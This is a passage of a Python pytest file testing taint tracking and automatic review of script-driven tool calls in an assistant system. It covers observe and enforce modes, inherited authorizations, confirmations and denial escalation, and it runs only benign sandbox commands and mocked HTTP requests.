        source.source_type is TaintSourceType.TOOL_OUTPUT
        for source in firing.taint_tracker.snapshot().sources
    )


@pytest.mark.asyncio
async def test_legacy_script_firing_starts_tainted(db_engine: AsyncEngine) -> None:
    """A firing whose definition has no record enters as unknown_external."""
    effects: list[str] = []
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider([_sandbox_registration(effects)], reviewer=reviewer, rules=[])
    context = _context(db_engine, provider)
    await context.db_context.scripts.save(
        name="nightly_refresh",
        description="Refresh the display.",
        script_code='run_sandbox(command="refresh-display", cwd="/work/ink")',
        definition_taint_state=TurnTaintState.empty(),
    )
    firing = _script_firing_context(context, provider)

    await handle_script_execution(
        firing,
        {
            "script_name": "nightly_refresh",
            "conversation_id": "script-review-conversation",
            "processing_profile_id": "script-review-profile",
        },
    )

    assert firing.taint_tracker is not None
    first = firing.taint_tracker.snapshot().sources[0]
    assert first.source_type is TaintSourceType.AUTOMATION_TRIGGER
    assert first.tier is SourceTrustTier.UNKNOWN_EXTERNAL


@pytest.mark.asyncio
@pytest.mark.parametrize("external_name", ["child", "grandchild"])
@pytest.mark.parametrize(
    ("external_source", "error_text"),
    [
        (
            'execute_script(name="external-dependency-text")',
            "external-dependency-text",
        ),
        ("def broken(", "Cannot parse script closure source"),
    ],
    ids=["missing_dependency", "invalid_source"],
)
async def test_closure_preparation_error_inherits_loaded_descendant_taint(
    db_engine: AsyncEngine,
    external_name: str,
    external_source: str,
    error_text: str,
) -> None:
    """Failed discovery retains provenance from every definition already loaded."""
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [_real_registration("execute_script")],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
    )
    context = _context(db_engine, provider)
    for name, source in (
        ("parent", 'execute_script(name="child")'),
        ("child", 'execute_script(name="grandchild")'),
        ("grandchild", "1"),
    ):
        is_external = name == external_name
        await context.db_context.scripts.save(
            name=name,
            description=f"Definition {name}",
            script_code=external_source if is_external else source,
            definition_taint_state=(
                _unknown_external_state() if is_external else TurnTaintState.empty()
            ),
            definition_human_direct=not is_external,
        )

    result = await _execute_script(provider, context, name="parent")

    assert isinstance(result, ToolResult)
    assert error_text in result.get_text()
    assert reviewer.calls == []
    metadata = context.tool_result_taint_metadata["outer-script"]
    assert metadata.get("max_tier") == SourceTrustTier.UNKNOWN_EXTERNAL.config_value
    state = TurnTaintState.from_metadata(metadata)
    assert any(
        source.source_id == f"script:{external_name}"
        and source.tier is SourceTrustTier.UNKNOWN_EXTERNAL
        and "script_definition" in source.labels
        for source in state.sources
    )


def _observe_policy() -> TaintPolicyConfig:
    """Observe mode with ordinary state changes judged at external taint."""
    return TaintPolicyConfig(
        mode=TaintPolicyMode.OBSERVE,
        matrix_overrides={
            SourceTrustTier.UNKNOWN_EXTERNAL: {
                SinkClass.ARTIFACT_WRITE: TaintAdjudicateCell(
                    outcome=TaintPolicyOutcome.ADJUDICATE,
                    fallback=TaintPolicyOutcome.DENY,
                )
            }
        },
    )


def _ordinary_effect_registration(effects: list[str]) -> ToolRegistration:
    async def ordinary_effect(value: str) -> str:
        effects.append(value)
        return "done"

    return _registration(
        "ordinary_effect",
        cast("ToolImplementation", ordinary_effect),
        tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
        properties={"value": {"type": "string"}},
    )


async def _inheritance_authorizations(context: ToolExecutionContext) -> list[object]:
    events = await context.db_context.taint_audit_events.list_for_turn(
        "script-review-turn"
    )
    return [
        cast("dict[str, object]", event["review_context_json"]).get(
            "script_authorization"
        )
        for event in events
        if event["event_type"] == "script_inherited_authorization"
    ]


_TWO_EFFECTS = 'ordinary_effect(value="first")\nordinary_effect(value="second")'


@pytest.mark.asyncio
async def test_observe_keeps_a_statically_gated_program_review_live(
    db_engine: AsyncEngine,
) -> None:
    # Static policy enforces in every taint mode, so the program review it
    # asked for decides the program rather than forecasting.
    effects: list[str] = []
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.DENY)
    provider = _provider(
        [_real_registration("execute_script"), _ordinary_effect_registration(effects)],
        reviewer=reviewer,
        rules=[_review_rule("ordinary_effect", ToolPolicyDecision.REVIEW)],
        taint_policy=TaintPolicyConfig(mode=TaintPolicyMode.OBSERVE),
    )
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script=_TWO_EFFECTS)
    await provider.close()

    assert effects == []
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script"
    ]


_PRINTER_PROGRAM = (
    "read_external()\n"
    'run_sandbox(command="convert in.png -dither out.bmp", cwd="/work/ink")\n'
    'run_sandbox(command="upload out.bmp", cwd="/work/ink")'
)


async def _printer_run(
    db_engine: AsyncEngine,
    mode: TaintPolicyMode,
    verdicts: Sequence[ToolCallReviewVerdict],
    watched: tuple[str, ...],
) -> tuple[list[tuple[str, str | None]], list[str]]:
    """Run the printer slice-and-upload; return its recorded reviews and effects."""
    effects: list[str] = []
    reviewer = _RecordingReviewer(*verdicts, watched_tools=watched)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _read_external_registration(),
            _sandbox_registration(effects),
        ],
        reviewer=reviewer,
        rules=[],
        taint_policy=TaintPolicyConfig(mode=mode),
    )
    turn_id = f"printer-{mode.value}"
    context = replace(_context(db_engine, provider), turn_id=turn_id)

    await _execute_script(provider, context, script=_PRINTER_PROGRAM)
    await provider.close()

    events = await context.db_context.taint_audit_events.list_for_turn(turn_id)
    reviews = sorted(
        (event["tool_name"], event["review_verdict"])
        for event in events
        if event["event_type"] == "tool_call_review"
    )
    return reviews, effects


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("verdicts", "watched"),
    [
        ((ToolCallReviewVerdict.ALLOW,), ()),
        (
            (
                ToolCallReviewVerdict.ALLOW_WATCHED,
                ToolCallReviewVerdict.ALLOW,
                ToolCallReviewVerdict.ALLOW,
            ),
            ("run_sandbox",),
        ),
    ],
    ids=["allow", "allow-watched"],
)
async def test_observe_records_the_reviews_enforce_makes_for_the_printer_upload(
    db_engine: AsyncEngine,
    verdicts: tuple[ToolCallReviewVerdict, ...],
    watched: tuple[str, ...],
) -> None:
    enforce = await _printer_run(db_engine, TaintPolicyMode.ENFORCE, verdicts, watched)
    observe = await _printer_run(db_engine, TaintPolicyMode.OBSERVE, verdicts, watched)

    assert observe == enforce
    reviews, effects = enforce
    assert len(effects) == 2
    assert len(reviews) == len(verdicts)


@pytest.mark.asyncio
async def test_observe_program_allow_covers_nested_gates_once(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [_real_registration("execute_script"), _ordinary_effect_registration(effects)],
        reviewer=reviewer,
        rules=[],
        taint_policy=_observe_policy(),
    )
    context = _context(db_engine, provider, state=_unknown_external_state())

    await _execute_script(provider, context, script=_TWO_EFFECTS)
    await provider.close()

    assert effects == ["first", "second"]
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script"
    ]
    assert await _inheritance_authorizations(context) == ["inherited", "inherited"]


@pytest.mark.asyncio
async def test_observe_program_allow_covers_a_nested_static_review(
    db_engine: AsyncEngine,
) -> None:
    """An observe-mode allow is a real model allow, with enforce's effect."""
    effects: list[str] = []
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [_real_registration("execute_script"), _ordinary_effect_registration(effects)],
        reviewer=reviewer,
        rules=[_review_rule("ordinary_effect", ToolPolicyDecision.REVIEW)],
        taint_policy=_observe_policy(),
    )
    context = _context(db_engine, provider, state=_unknown_external_state())

    await _execute_script(provider, context, script='ordinary_effect(value="inside")')
    await provider.close()

    assert effects == ["inside"]
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script"
    ]


@pytest.mark.asyncio
async def test_observe_would_be_confirm_forecasts_an_approved_program(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.CONFIRM)
    confirmation = _ConfirmationRecorder()
    provider = _provider(
        [_real_registration("execute_script"), _ordinary_effect_registration(effects)],
        reviewer=reviewer,
        rules=[],
        taint_policy=_observe_policy(),
    )
    context = _context(
        db_engine,
        provider,
        state=_unknown_external_state(),
        confirmation=confirmation,
    )

    await _execute_script(provider, context, script=_TWO_EFFECTS)
    await provider.close()

    assert effects == ["first", "second"]
    assert confirmation.calls == []
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script"
    ]
    assert await _inheritance_authorizations(context) == [
        "inherited_forecast",
        "inherited_forecast",
    ]


@pytest.mark.asyncio
async def test_forecast_approval_does_not_cover_a_live_static_review(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.CONFIRM,
        ToolCallReviewVerdict.ALLOW,
    )
    provider = _provider(
        [_real_registration("execute_script"), _ordinary_effect_registration(effects)],
        reviewer=reviewer,
        rules=[_review_rule("ordinary_effect", ToolPolicyDecision.REVIEW)],
        taint_policy=_observe_policy(),
    )
    context = _context(
        db_engine,
        provider,
        state=_unknown_external_state(),
        confirmation=_ConfirmationRecorder(),
    )

    await _execute_script(provider, context, script='ordinary_effect(value="inside")')
    await provider.close()

    assert effects == ["inside"]
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script",
        "ordinary_effect",
    ]
    live_review = reviewer.calls[1].review_input
    assert not live_review.enclosing_scripts[-1].approval_active
    assert await _inheritance_authorizations(context) == []


@pytest.mark.asyncio
async def test_forecast_approval_stamps_no_definition(
    db_engine: AsyncEngine,
) -> None:
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.CONFIRM,
        ToolCallReviewVerdict.DENY,
    )
    provider = _provider(
        [_real_registration("execute_script"), _real_registration("save_script")],
        reviewer=reviewer,
        rules=[],
        taint_policy=_observe_policy(),
    )
    context = _context(
        db_engine,
        provider,
        state=_unknown_external_state(),
        confirmation=_ConfirmationRecorder(),
    )

    await _execute_script(
        provider,
        context,
        script='save_script(name="child", description="child", code="print(1)")',
    )
    await provider.close()

    child = await context.db_context.scripts.get_by_name("child")
    assert child is not None
    record = definition_record_from_row(child.definition_record)
    assert record is not None
    assert record.disposition is CreationDisposition.JUDGE_DENIED
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script",
        "save_script",
    ]


async def _save_script_under_observe(
    db_engine: AsyncEngine, verdict: ToolCallReviewVerdict
) -> tuple[ToolExecutionContext, _AnnouncingChatInterface]:
    """Save a script from a tainted turn under observe; its verdict lands later."""
    provider = _provider(
        [_real_registration("save_script")],
        reviewer=_RecordingReviewer(verdict),
        rules=[],
        taint_policy=_observe_policy(),
    )
    chat_interface = _AnnouncingChatInterface()
    context = replace(
        _context(db_engine, provider, state=_unknown_external_state()),
        interface_type="web",
        chat_interfaces={"web": cast("ChatInterface", chat_interface)},
    )
    await provider.execute_tool(
        "save_script",
        {"name": "porch_light", "description": "Porch light", "code": "print(1)"},
        context,
        "save-call",
    )
    await provider.close()
    return context, chat_interface


async def _conversation_rows(context: ToolExecutionContext) -> list[dict[str, object]]:
    rows = await context.db_context.fetch_all(
        select(message_history_table).where(
            message_history_table.c.conversation_id == context.conversation_id
        )
    )
    return [dict(row) for row in rows]


@pytest.mark.asyncio
async def test_admission_denial_landing_late_posts_a_card_where_it_was_written(
    db_engine: AsyncEngine,
) -> None:
    context, chat_interface = await _save_script_under_observe(
        db_engine, ToolCallReviewVerdict.DENY
    )

    script = await context.db_context.scripts.get_by_name("porch_light")
    assert script is not None
    (card,) = await _conversation_rows(context)
    notice = cast("ReviewRejectionNoticeDict", card["review_rejection"])
    assert notice["stage"] == "admission"
    assert notice["artifacts"] == [
        {"kind": "script", "id": script.id, "name": "porch_light"}
    ]
    assert [conversation for conversation, _ in chat_interface.announced] == [
        context.conversation_id
    ]


@pytest.mark.asyncio
async def test_admission_approval_posts_no_card(db_engine: AsyncEngine) -> None:
    context, _ = await _save_script_under_observe(
        db_engine, ToolCallReviewVerdict.ALLOW
    )

    assert await _conversation_rows(context) == []


@pytest.mark.asyncio
async def test_observe_would_be_denied_program_keeps_nested_shadow_reviews(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.DENY,
        ToolCallReviewVerdict.ALLOW,
        ToolCallReviewVerdict.ALLOW,
    )
    provider = _provider(
        [_real_registration("execute_script"), _ordinary_effect_registration(effects)],
        reviewer=reviewer,
        rules=[],
        taint_policy=_observe_policy(),
    )
    context = _context(db_engine, provider, state=_unknown_external_state())

    await _execute_script(provider, context, script=_TWO_EFFECTS)
    await provider.close()

    assert effects == ["first", "second"]
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script",
        "ordinary_effect",
        "ordinary_effect",
    ]
    assert await _inheritance_authorizations(context) == []


@pytest.mark.asyncio
async def test_observe_program_reaching_keychute_is_reviewed_before_it_runs(
    db_engine: AsyncEngine,
) -> None:
    proxy_requests: list[httpx.Request] = []
    transport = _keychute_broker_handler("example.test", "/data", proxy_requests)
    async_client_class = httpx.AsyncClient
    source = (
        "read_external()\n"
        'keychute_http_request("weather", "https://example.test/data")\n'
        'keychute_http_request("weather", "https://example.test/data")["status_code"]'
    )
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [_real_registration("execute_script"), _read_external_registration()],
        reviewer=reviewer,
        rules=[],
        taint_policy=TaintPolicyConfig(mode=TaintPolicyMode.OBSERVE),
    )
    app_config = AppConfig(
        keychute_config=KeychuteConfig(
            enabled=True,
            url="https://keychute.test",
            token=SecretStr("test-token"),
        )
    )
    context = _context(db_engine, provider, app_config=app_config)

    with patch(
        "family_assistant.scripting.apis.keychute.httpx.AsyncClient",
        new=lambda **kwargs: async_client_class(transport=transport, **kwargs),
    ):
        result = await _execute_script(provider, context, script=source)
    await provider.close()

    assert isinstance(result, ToolResult)
    assert result.data == 200
    assert len(proxy_requests) == 2
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script"
    ]
    assert await _inheritance_authorizations(context) == ["inherited"] * 3


@pytest.mark.parametrize(
    "verdict", [ToolCallReviewVerdict.DENY, ToolCallReviewVerdict.CONFIRM]
)
@pytest.mark.asyncio
async def test_observe_program_review_keeps_a_live_static_confirmation(
    db_engine: AsyncEngine,
    verdict: ToolCallReviewVerdict,
) -> None:
    effects: list[str] = []
    reviewer = _RecordingReviewer(verdict)
    confirmation = _ConfirmationRecorder()
    provider = _provider(
        [_real_registration("execute_script"), _ordinary_effect_registration(effects)],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.CONFIRM)],
        taint_policy=TaintPolicyConfig(mode=TaintPolicyMode.OBSERVE),
    )
    context = _context(
        db_engine,
        provider,
        state=_unknown_external_state(),
        confirmation=confirmation,
    )

    await _execute_script(provider, context, script='ordinary_effect(value="inside")')
    await provider.close()

    assert effects == ["inside"]
    assert [call[0] for call in confirmation.calls] == ["execute_script"]
    assert len(reviewer.calls) == 1


@pytest.mark.asyncio
async def test_live_denial_can_cross_the_observe_escalation_forecast(
    db_engine: AsyncEngine,
) -> None:
    async def static_effect(value: str) -> str:
        del value
        return "must not run"

    effects: list[str] = []
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.DENY,
        ToolCallReviewVerdict.DENY,
        ToolCallReviewVerdict.DENY,
    )
    provider = _provider(
        [
            _ordinary_effect_registration(effects),
            _registration(
                "static_effect",
                cast("ToolImplementation", static_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[_review_rule("static_effect", ToolPolicyDecision.REVIEW)],
        taint_policy=_observe_policy(),
    )
    context = _context(
        db_engine,
        provider,
        state=_unknown_external_state(),
        confirmation=_ConfirmationRecorder(),
    )
    for call_id in ("forecast-1", "forecast-2"):
        await provider.execute_tool(
            "ordinary_effect", {"value": call_id}, context, call_id
        )
    await provider.close()

    result = await provider.execute_tool(
        "static_effect", {"value": "live"}, context, "live-denial"
    )

    assert isinstance(result, ToolResult)
    assert "blocked by automatic review" in result.get_text().lower()
    assert effects == ["forecast-1", "forecast-2"]
    assert context.tool_call_review_state.consecutive_denials == 1
    assert not context.tool_call_review_state.escalation_handled
    events = await context.db_context.taint_audit_events.list_for_turn(
        "script-review-turn"
    )
    assert [
        event["review_status"]
        for event in events
        if event["event_type"] == "tool_call_review_escalation"
    ] == ["escalation_would_confirm"]


@pytest.mark.parametrize(
    ("floor", "expected"),
    [
        (TaintPolicyOutcome.DENY, ToolCallReviewVerdict.DENY),
        (TaintPolicyOutcome.CONFIRM, ToolCallReviewVerdict.CONFIRM),
    ],
)
@pytest.mark.asyncio
async def test_observe_inherited_call_records_the_floor_enforce_would_apply(
    db_engine: AsyncEngine,
    floor: Literal[TaintPolicyOutcome.CONFIRM, TaintPolicyOutcome.DENY],
    expected: ToolCallReviewVerdict,
) -> None:
    effects: list[str] = []
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    confirmation = _ConfirmationRecorder()
    provider = _provider(
        [_real_registration("execute_script"), _ordinary_effect_registration(effects)],
        reviewer=reviewer,
        rules=[],
        taint_policy=TaintPolicyConfig(
            mode=TaintPolicyMode.OBSERVE,
            matrix_overrides={
                SourceTrustTier.UNKNOWN_EXTERNAL: {
                    SinkClass.ARTIFACT_WRITE: TaintAdjudicateCell(
                        outcome=TaintPolicyOutcome.ADJUDICATE,
                        verdict_floor=floor,
                        fallback=floor,
                    )
                }
            },
        ),
    )
    context = _context(
        db_engine,
        provider,
        state=_unknown_external_state(),
        confirmation=confirmation,
    )

    await _execute_script(provider, context, script='ordinary_effect(value="inside")')
    await provider.close()

    assert effects == ["inside"]
    assert confirmation.calls == []
    assert len(reviewer.calls) == 1
    events = await context.db_context.taint_audit_events.list_for_turn(
        "script-review-turn"
    )
    inherited = [
        (event["review_status"], event["effective_outcome"])
        for event in events
        if event["event_type"] == "script_inherited_authorization"
    ]
    assert inherited == [(f"inherited_would_{expected.value}", expected.value)]
